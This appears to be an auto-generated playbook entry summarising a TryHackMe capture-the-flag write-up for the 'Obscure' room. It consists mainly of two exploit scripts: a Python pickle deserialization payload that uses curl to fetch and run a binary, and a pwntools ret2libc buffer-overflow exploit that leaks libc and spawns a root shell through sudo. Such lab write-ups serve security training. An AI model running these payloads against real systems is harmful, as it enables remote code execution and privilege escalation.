# Obscure

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2C34B175AD126CFF`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/obscured.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/obscured.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `decompilation`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Public tryhackme write-up for Obscure.

## Concept

Reproduce the documented solution for Obscure and recover the flag.

## Objective

Reproduce the documented solution for Obscure and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

nmap, curl, wget, netcat, python, pwntools, gdb, objdump, strings, file, openssl, ghidra, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
import pickle
import os
import base64
import pickletools

class Exploit(object):
	def __reduce__(self):
		return (os.system, (("curl {target_ip}:1234/client > /tmp/c;chmod +x /tmp/c;/tmp/c"),))

with open("exploit.pickle", "wb") as f:
	pickle.dump(Exploit(), f, pickle.HIGHEST_PROTOCOL)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
from pwn import *

libc = ELF('libc.so')

s = ssh(host='{target_ip}',user='zeeshan',keyfile='~/zeeshan.key')
p = s.process('/home/zeeshan/exploit_me')

elf = context.binary = p.elf
rop = ROP(elf)

p = s.process(argv='sudo /home/zeeshan/exploit_me',shell=True)

padding = b'A'*40
payload = padding
payload += p64(rop.find_gadget(['pop rdi', 'ret'])[0])
payload += p64(elf.got.gets)
payload += p64(elf.plt.puts)
payload += p64(elf.symbols.main)

print(p.recvline())
p.sendline(payload)
leak = u64(p.recvline().strip().ljust(8,b'\0'))
p.recvline()

log.info(f'Gets leak => {hex(leak)}')
libc.address = leak - libc.symbols.gets
log.info(f'Libc base => {hex(libc.address)}')

payload = padding
payload += p64(rop.find_gadget(['pop rdi', 'ret'])[0])
payload += p64(next(libc.search(b'/bin/sh')))
payload += p64(rop.find_gadget(['ret'])[0])
payload += p64(libc.symbols.system)

p.sendline(payload)
p.interactive()
```

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/obscured.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/obscured.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
